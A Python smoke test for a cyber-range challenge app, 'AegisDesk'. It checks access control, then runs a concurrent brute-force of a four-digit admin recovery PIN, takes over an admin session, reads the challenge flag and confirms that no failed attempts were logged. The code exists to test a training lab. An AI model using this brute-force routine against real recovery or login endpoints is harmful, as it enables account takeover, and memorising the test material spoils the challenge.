#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
CNS-A 靶场场景 14（logging-python-django）端到端冒烟测试。

仅依赖 Python 3 标准库，覆盖：
  1. /healthz 健康检查
  2. 首页为浅色「AegisDesk 运维支持台 / 支持专员登录」页面，不含题面、Hint、Flag 或 /verify 入口
  3. /recovery/ 管理员应急恢复页，展示 4 位 PIN 表单与“连续输错 5 次锁定 15 分钟并记录安全日志”的策略说明
  4. 前端仅用 textContent 渲染数据，不含 innerHTML 等 HTML 注入汇点；静态资源正常
  5. 未登录访问 /console/、/audit/ 被 302 跳回 /recovery/；/api/tickets 401；/api/admin/flag 403
  6. 支持专员 agent 登录、/api/me、/api/tickets、退出登录
  7. 普通专员会话无法进入管理员控制台 / 安全日志
  8. /api/recovery 输入校验（非 POST、非法 JSON、缺字段、位数/字符/类型错误）、错误 PIN 返回 200 ok=false
  9. 真实攻击：并发枚举 0000–9999 恢复 PIN → 命中后签发管理员会话 Cookie → /api/admin/flag 读取 Flag
 10. 攻击后 /audit/ 安全日志页：失败尝试统计为 0、锁定来源为 0、告警为 0、无任何失败事件
     （“失败尝试不记录、不告警、不锁定”的漏洞表现）
 11. /verify 负例与正例；提取到的 Flag 与调度器注入值一致
 12. Flag 文件不可经 HTTP 静态资源获取

用法：
  python scripts/smoke_test.py --base-url http://127.0.0.1:18014 \
      --expected-flag "flag{dev_logging_python_django_2026}" --expected-pin 7325

退出码：0 全部通过；1 存在失败项。
"""

from __future__ import annotations

import argparse
import concurrent.futures
import http.client
import http.cookiejar
import json
import re
import sys
import threading
import urllib.error
import urllib.parse
import urllib.request
from typing import Any

FLAG_PATTERN = re.compile(r"flag\{[^{}\r\n]+\}")
SESSION_COOKIE_NAME = "aegisdesk_session"


def new_opener(jar: http.cookiejar.CookieJar | None = None) -> urllib.request.OpenerDirector:
    jar = jar if jar is not None else http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: D401
        return None


def call(
    opener: urllib.request.OpenerDirector,
    method: str,
    url: str,
    data: bytes | None = None,
    headers: dict[str, str] | None = None,
    timeout: float = 20.0,
) -> tuple[int, dict[str, str], str]:
    """返回 (status, headers, body_text)，4xx/5xx 不抛异常。"""
    req = urllib.request.Request(url, data=data, method=method, headers=headers or {})
    try:
        with opener.open(req, timeout=timeout) as resp:
            resp_headers = {k.lower(): v for k, v in resp.headers.items()}
            body = resp.read().decode("utf-8", errors="replace")
            return resp.status, resp_headers, body
    except urllib.error.HTTPError as err:
        resp_headers = {k.lower(): v for k, v in err.headers.items()} if err.headers else {}
        body = err.read().decode("utf-8", errors="replace") if err.fp else ""
        return err.code, resp_headers, body


def json_post(
    opener: urllib.request.OpenerDirector,
    url: str,
    payload: Any,
    headers: dict[str, str] | None = None,
) -> tuple[int, dict[str, str], str]:
    merged = {"Content-Type": "application/json; charset=utf-8", "Accept": "application/json"}
    if headers:
        merged.update(headers)
    return call(opener, "POST", url, data=json.dumps(payload, ensure_ascii=False).encode("utf-8"), headers=merged)


def parse_json(body: str) -> dict[str, Any]:
    try:
        value = json.loads(body)
    except (json.JSONDecodeError, TypeError):
        return {}
    return value if isinstance(value, dict) else {}


def extract_session_cookie(set_cookies: list[str]) -> str:
    for raw in set_cookies:
        first = raw.split(";", 1)[0].strip()
        if first.startswith(SESSION_COOKIE_NAME + "="):
            return first
    return ""


def _new_http_connection(base: str) -> http.client.HTTPConnection:
    parsed = urllib.parse.urlsplit(base)
    host = parsed.hostname or "127.0.0.1"
    if parsed.scheme == "https":
        return http.client.HTTPSConnection(host, parsed.port or 443, timeout=15)
    return http.client.HTTPConnection(host, parsed.port or 80, timeout=15)


def _send_pin(conn: http.client.HTTPConnection, pin: str) -> tuple[int, str, list[str]]:
    """在一条复用的 HTTP 长连接上 POST /api/recovery，返回 (status, body, Set-Cookie 列表)。"""

    body = json.dumps({"pin": pin}).encode("utf-8")
    conn.request(
        "POST",
        "/api/recovery",
        body=body,
        headers={
            "Content-Type": "application/json",
            "Accept": "application/json",
            "Connection": "keep-alive",
        },
    )
    resp = conn.getresponse()
    raw = resp.read().decode("utf-8", errors="replace")
    set_cookies = resp.headers.get_all("Set-Cookie") or []
    return resp.status, raw, set_cookies


def brute_force_pin(base: str, max_workers: int = 12) -> dict[str, Any]:
    """并发枚举 0000–9999，直到某个 PIN 返回 {"ok": true} 并捕获其 Set-Cookie。

    每个工作线程复用一条 HTTP keep-alive 长连接（仅 12 条 TCP 连接），
    避免上万次短连接把本地临时端口耗尽；若服务端因 keep-alive 超时关闭了空闲连接，
    线程会自动重连并重发当前 PIN。
    """

    stop = threading.Event()
    guard = threading.Lock()
    result: dict[str, Any] = {"pin": None, "cookie": "", "attempts": 0, "status": None}
    candidates = [f"{i:04d}" for i in range(10000)]
    size = (len(candidates) + max_workers - 1) // max_workers
    slices = [candidates[i : i + size] for i in range(0, len(candidates), size)]

    def worker(pins: list[str]) -> None:
        conn = _new_http_connection(base)
        try:
            for pin in pins:
                if stop.is_set():
                    return
                status: int | None = None
                raw = ""
                set_cookies: list[str] = []
                for _attempt in range(3):
                    try:
                        status, raw, set_cookies = _send_pin(conn, pin)
                        break
                    except (http.client.HTTPException, OSError):
                        try:
                            conn.close()
                        except Exception:
                            pass
                        conn = _new_http_connection(base)
                if status is None:
                    continue
                with guard:
                    result["attempts"] += 1
                if status == 200 and parse_json(raw).get("ok") is True:
                    cookie = extract_session_cookie(set_cookies)
                    with guard:
                        if result["pin"] is None:
                            result["pin"] = pin
                            result["cookie"] = cookie
                            result["status"] = status
                    stop.set()
                    return
        finally:
            try:
                conn.close()
            except Exception:
                pass

    with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as pool:
        futures = [pool.submit(worker, chunk) for chunk in slices]
        for future in concurrent.futures.as_completed(futures):
            future.result()
    return result


class Checker:
    def __init__(self) -> None:
        self.passed = 0
        self.failed = 0

    def check(self, name: str, condition: bool, detail: str = "") -> None:
        if condition:
            self.passed += 1
            print(f"[PASS] {name}" + (f" | {detail}" if detail else ""))
        else:
            self.failed += 1
            print(f"[FAIL] {name}" + (f" | {detail}" if detail else ""))


def main() -> int:
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    parser = argparse.ArgumentParser(description="logging-python-django end-to-end smoke test")
    parser.add_argument("--base-url", default="http://127.0.0.1:8000", help="靶场实例访问地址")
    parser.add_argument(
        "--expected-flag",
        default="",
        help="期望的 flag（调度器注入值）；不填则仅按 flag{...} 格式与 /verify 结果验证",
    )
    parser.add_argument(
        "--expected-pin",
        default="",
        help="期望的 4 位恢复 PIN（RECOVERY_PIN 注入值）；不填则只要枚举命中任意 4 位 PIN 即通过",
    )
    args = parser.parse_args()
    base = args.base_url.rstrip("/")
    expected = args.expected_flag
    expected_pin = args.expected_pin.strip()
    c = Checker()

    anon = urllib.request.build_opener(NoRedirect())
    agent_jar = http.cookiejar.CookieJar()
    agent = new_opener(agent_jar)

    print(f"=== logging-python-django smoke test | base={base} ===")

    # 1. 健康检查
    status, _, health_body = call(anon, "GET", f"{base}/healthz")
    health = parse_json(health_body)
    c.check(
        "healthz returns 200 UP with app=AegisDesk",
        status == 200 and health.get("status") == "UP" and health.get("app") == "AegisDesk",
        f"HTTP {status} {health_body.strip()}",
    )

    # 2. 首页与静态资源
    status, _, home = call(anon, "GET", f"{base}/")
    c.check(
        "home page renders the light AegisDesk sign-in UI",
        status == 200
        and "AegisDesk 运维支持台" in home
        and "支持专员登录" in home
        and 'id="loginForm"' in home
        and 'id="username"' in home
        and 'id="password"' in home
        and "agent" in home
        and "aegis123456" in home,
        f"HTTP {status} bytes={len(home.encode('utf-8'))}",
    )
    leak_tokens = ("漏洞", "题目", "Hint", "提交 Flag", "flag{", "/verify", "分值", "枚举", "爆破", "暴力")
    c.check(
        "home page contains no challenge hints, verify endpoint or flag form",
        all(token not in home for token in leak_tokens),
        "only brand, sign-in form and demo account hint are rendered",
    )
    c.check(
        "health and home do not directly leak the flag",
        "flag{" not in health_body
        and "flag{" not in home
        and (not expected or (expected not in health_body and expected not in home)),
        "no flag value in /healthz or /",
    )

    status, _, recovery_html = call(anon, "GET", f"{base}/recovery/")
    c.check(
        "recovery page renders the 4-digit emergency PIN form",
        status == 200
        and "管理员应急恢复" in recovery_html
        and 'id="recoveryForm"' in recovery_html
        and 'id="pin"' in recovery_html
        and "连续输错 5 次" in recovery_html
        and "恢复须知" in recovery_html,
        f"HTTP {status} bytes={len(recovery_html.encode('utf-8'))}",
    )
    c.check(
        "recovery page contains no challenge hints, verify endpoint or flag value",
        all(token not in recovery_html for token in leak_tokens)
        and (not expected or expected not in recovery_html),
        "only brand, PIN form and policy copy are rendered",
    )

    status, _, app_js = call(anon, "GET", f"{base}/static/desk/app.js")
    c.check(
        "front-end renders server data with textContent and has no HTML injection sink",
        status == 200
        and "textContent" in app_js
        and "innerHTML" not in app_js
        and "insertAdjacentHTML" not in app_js
        and "outerHTML" not in app_js
        and "document.write" not in app_js
        and "eval(" not in app_js,
        f"HTTP {status} bytes={len(app_js)}",
    )
    status, headers, _ = call(anon, "GET", f"{base}/static/desk/style.css")
    c.check(
        "light-theme stylesheet is served with the expected content type",
        status == 200 and "text/css" in headers.get("content-type", ""),
        f"HTTP {status} Content-Type={headers.get('content-type', '')}",
    )

    # 3. 未登录访问控制
    for path, location in (("/console/", "/recovery/"), ("/audit/", "/recovery/")):
        status, headers, body = call(anon, "GET", f"{base}{path}")
        c.check(
            f"unauthenticated {path} redirects (302) to {location}",
            status == 302 and headers.get("location", "") == location and "flag{" not in body,
            f"HTTP {status} Location={headers.get('location', '')}",
        )
    status, _, body = call(anon, "GET", f"{base}/api/admin/flag", headers={"Accept": "application/json"})
    c.check(
        "unauthenticated GET /api/admin/flag returns 403 and leaks nothing",
        status == 403 and "flag{" not in body,
        f"HTTP {status} {body.strip()[:80]}",
    )
    status, _, body = call(anon, "GET", f"{base}/api/tickets", headers={"Accept": "application/json"})
    c.check(
        "unauthenticated GET /api/tickets returns 401",
        status == 401 and "flag{" not in body,
        f"HTTP {status} {body.strip()[:80]}",
    )
    status, _, body = call(anon, "GET", f"{base}/api/me", headers={"Accept": "application/json"})
    me = parse_json(body)
    c.check(
        "unauthenticated /api/me reports authenticated=false",
        status == 200 and me.get("authenticated") is False and me.get("admin") is False,
        f"HTTP {status} {body.strip()[:100]}",
    )

    # 4. 支持专员登录
    status, _, body = json_post(agent, f"{base}/api/login", {"username": "agent", "password": "wrong-password"})
    c.check("wrong password is rejected with 401", status == 401, f"HTTP {status} {body.strip()[:80]}")

    status, _, body = json_post(agent, f"{base}/api/login", {"username": "agent"})
    c.check("login without password is rejected with 400", status == 400, f"HTTP {status} {body.strip()[:80]}")

    status, _, body = json_post(agent, f"{base}/api/login", {"username": "agent", "password": "aegis123456"})
    login = parse_json(body)
    c.check(
        "demo account agent signs in and receives a session cookie",
        status == 200 and login.get("ok") is True and isinstance(login.get("agent"), dict),
        f"HTTP {status} {body.strip()[:120]}",
    )

    status, _, body = call(agent, "GET", f"{base}/api/me", headers={"Accept": "application/json"})
    me = parse_json(body)
    agent_info = me.get("agent") if isinstance(me.get("agent"), dict) else {}
    c.check(
        "/api/me reports the signed-in agent (admin=false)",
        status == 200
        and me.get("authenticated") is True
        and agent_info.get("username") == "agent"
        and me.get("admin") is False,
        f"HTTP {status} {body.strip()[:120]}",
    )

    status, _, body = call(agent, "GET", f"{base}/api/tickets", headers={"Accept": "application/json"})
    tickets = parse_json(body).get("tickets", [])
    ticket_ids = sorted(t.get("id") for t in tickets if isinstance(t, dict))
    c.check(
        "signed-in agent loads the four support tickets and no flag leaks",
        status == 200
        and ticket_ids == ["TK-2041", "TK-2042", "TK-2043", "TK-2044"]
        and "flag{" not in body,
        f"HTTP {status} ids={ticket_ids}",
    )

    status, _, home_agent = call(agent, "GET", f"{base}/")
    c.check(
        "home page renders the ticket queue for the signed-in agent",
        status == 200 and 'id="ticketList"' in home_agent and "待办工单" in home_agent and 'id="loginForm"' not in home_agent,
        f"HTTP {status} bytes={len(home_agent.encode('utf-8'))}",
    )

    # 用 NoRedirect 的匿名 opener 携带专员 Cookie，观察服务端 302 而不是跟随后的 200。
    agent_cookie = "; ".join(f"{cookie.name}={cookie.value}" for cookie in agent_jar)
    for path, location in (("/console/", "/recovery/"), ("/audit/", "/recovery/")):
        status, headers, _ = call(anon, "GET", f"{base}{path}", headers={"Cookie": agent_cookie})
        c.check(
            f"agent session (non-admin) is redirected away from {path} (302 -> {location})",
            status == 302 and headers.get("location", "") == location,
            f"HTTP {status} Location={headers.get('location', '')}",
        )
    status, _, body = call(agent, "GET", f"{base}/api/admin/flag", headers={"Accept": "application/json"})
    c.check(
        "agent session gets 403 on /api/admin/flag and no flag leaks",
        status == 403 and "flag{" not in body,
        f"HTTP {status} {body.strip()[:80]}",
    )

    # 5. /api/recovery 输入校验
    status, _, body = call(anon, "GET", f"{base}/api/recovery")
    c.check("GET /api/recovery is rejected with 405", status == 405, f"HTTP {status} {body.strip()[:80]}")

    status, _, body = call(
        anon,
        "POST",
        f"{base}/api/recovery",
        data=b"{not-json",
        headers={"Content-Type": "application/json"},
    )
    c.check("malformed JSON body is rejected with 400", status == 400, f"HTTP {status} {body.strip()[:80]}")

    for label, payload in (
        ("missing pin field", {}),
        ("2-digit pin", {"pin": "12"}),
        ("5-digit pin", {"pin": "12345"}),
        ("alphabetic pin", {"pin": "abcd"}),
        ("numeric (non-string) pin", {"pin": 1234}),
    ):
        status, _, body = json_post(anon, f"{base}/api/recovery", payload)
        data = parse_json(body)
        c.check(
            f"{label} is rejected with 400 and does not sign in",
            status == 400 and data.get("ok") is False and "flag{" not in body,
            f"HTTP {status} {body.strip()[:80]}",
        )

    wrong_pin = "0000" if expected_pin != "0000" else "0001"
    status, _, body = json_post(anon, f"{base}/api/recovery", {"pin": wrong_pin})
    data = parse_json(body)
    c.check(
        f"wrong 4-digit pin {wrong_pin} returns 200 ok=false with the uniform message",
        status == 200 and data.get("ok") is False and data.get("message") == "恢复 PIN 不正确。",
        f"HTTP {status} {body.strip()[:80]}",
    )

    # 6. 真实攻击：并发枚举 0000–9999
    brute = brute_force_pin(base)
    found_pin = brute["pin"]
    admin_cookie = brute["cookie"]
    c.check(
        "brute-forcing /api/recovery over 0000-9999 finds the PIN and issues an admin session cookie",
        isinstance(found_pin, str) and len(found_pin) == 4 and found_pin.isdigit() and bool(admin_cookie),
        f"pin={found_pin} attempts={brute['attempts']} cookie={'present' if admin_cookie else 'missing'}",
    )
    c.check(
        "brute force needed at most 10000 requests (no rate limit / lockout was ever triggered)",
        1 <= brute["attempts"] <= 10000 + 64,
        f"attempts={brute['attempts']} for pin={found_pin}",
    )
    if expected_pin:
        c.check(
            "brute-forced PIN equals the injected RECOVERY_PIN",
            found_pin == expected_pin,
            f"expected={expected_pin} found={found_pin}",
        )
    admin_headers = {"Cookie": admin_cookie, "Accept": "application/json"}

    # 7. 管理员会话：控制台、Flag、安全日志
    status, _, body = call(anon, "GET", f"{base}/api/me", headers=admin_headers)
    me = parse_json(body)
    c.check(
        "recovered session cookie is recognised as admin by /api/me",
        status == 200 and me.get("admin") is True and "flag{" not in body,
        f"HTTP {status} {body.strip()[:100]}",
    )

    status, _, console_html = call(anon, "GET", f"{base}/console/", headers=admin_headers)
    c.check(
        "admin can load /console/ shell (flag is loaded via API, not embedded in HTML)",
        status == 200
        and "管理员控制台" in console_html
        and 'id="flagValue"' in console_html
        and "flag{" not in console_html,
        f"HTTP {status} bytes={len(console_html.encode('utf-8'))}",
    )

    status, _, body = call(anon, "GET", f"{base}/api/admin/flag", headers=admin_headers)
    data = parse_json(body)
    extracted_flag = data.get("flag", "") if isinstance(data.get("flag"), str) else ""
    match = FLAG_PATTERN.search(extracted_flag)
    c.check(
        "admin session reads the instance flag from /api/admin/flag",
        status == 200 and bool(match),
        f"HTTP {status} body={body.strip()[:120]}",
    )
    if extracted_flag and not match:
        extracted_flag = ""
    if match and not extracted_flag:
        extracted_flag = match.group(0)

    status, headers, _ = call(anon, "GET", f"{base}/recovery/", headers={"Cookie": admin_cookie})
    c.check(
        "admin visiting /recovery/ is redirected to /console/ (302)",
        status == 302 and headers.get("location", "") == "/console/",
        f"HTTP {status} Location={headers.get('location', '')}",
    )

    status, _, audit_html = call(anon, "GET", f"{base}/audit/", headers={"Cookie": admin_cookie})
    c.check(
        "admin can open the security audit page /audit/",
        status == 200 and "安全日志与告警" in audit_html and 'id="statFailures"' in audit_html,
        f"HTTP {status} bytes={len(audit_html.encode('utf-8'))}",
    )
    m_fail = re.search(r'id="statFailures">\s*(\d+)\s*<', audit_html)
    m_lock = re.search(r'id="statLocked">\s*(\d+)\s*<', audit_html)
    m_alert = re.search(r'id="statAlerts">\s*(\d+)\s*<', audit_html)
    failures = m_fail.group(1) if m_fail else "?"
    locked = m_lock.group(1) if m_lock else "?"
    alerts = m_alert.group(1) if m_alert else "?"
    c.check(
        "after thousands of failed PIN attempts the audit page still reports 0 failures, 0 locked sources, 0 alerts",
        failures == "0" and locked == "0" and alerts == "0",
        f"failures={failures} locked={locked} alerts={alerts} attempts={brute['attempts']}",
    )
    c.check(
        "audit page lists no failure/lock events (failures were never recorded) and shows no alerts",
        'id="alertsEmpty"' in audit_html
        and "alert-item" not in audit_html
        and "已临时锁定" not in audit_html
        and "RECOVERY_FAILURE" not in audit_html,
        "no failure event rows, no lockout alert",
    )
    c.check(
        "audit page only contains the success-path events (recovery success)",
        "RECOVERY_SUCCESS" in audit_html and "管理员应急恢复成功" in audit_html,
        "only success events are recorded",
    )

    # 8. /verify
    for name, payload in (
        ("/verify rejects wrong flag", {"flag": "flag{definitely_wrong}"}),
        ("/verify rejects missing flag field", {"not_flag": "x"}),
        ("/verify rejects empty flag", {"flag": ""}),
        ("/verify rejects non-string flag", {"flag": 12345}),
    ):
        status, _, body = json_post(anon, f"{base}/verify", payload)
        c.check(
            name,
            status == 200 and parse_json(body).get("passed") is False,
            f"HTTP {status} {body.strip()}",
        )
    status, _, body = json_post(anon, f"{base}/verify", {"flag": extracted_flag})
    c.check(
        "/verify accepts the flag read through the recovered admin session",
        status == 200 and parse_json(body).get("passed") is True and extracted_flag != "",
        f"HTTP {status} {body.strip()} | flag={extracted_flag}",
    )
    if expected:
        c.check(
            "flag extracted through the recovered admin session equals the expected injected flag",
            extracted_flag == expected,
            f"expected={expected} extracted={extracted_flag}",
        )
    else:
        c.check(
            "flag extracted through the recovered admin session matches the flag{...} format",
            bool(FLAG_PATTERN.fullmatch(extracted_flag)),
            f"extracted={extracted_flag}",
        )
    status, _, body = call(anon, "GET", f"{base}/verify")
    c.check("GET /verify is rejected with 405", status == 405, f"HTTP {status} {body.strip()[:80]}")

    # 9. Flag 文件不能经 HTTP 静态资源直接获取
    static_checks = []
    for path in ("/flag", "/flag.txt", "/app/flag.txt", "/app/private/flag.txt", "/static/../flag"):
        status, _, body = call(anon, "GET", f"{base}{path}")
        static_checks.append((path, status, "flag{" not in body and (not expected or expected not in body)))
    c.check(
        "flag files are not publicly served over HTTP",
        all(status in (400, 403, 404) and clean for _, status, clean in static_checks),
        ", ".join(f"{path}={status}" for path, status, _ in static_checks),
    )

    total = c.passed + c.failed
    print(f"=== RESULT: {c.passed}/{total} checks passed, {c.failed} failed ===")
    return 0 if c.failed == 0 else 1


if __name__ == "__main__":
    sys.exit(main())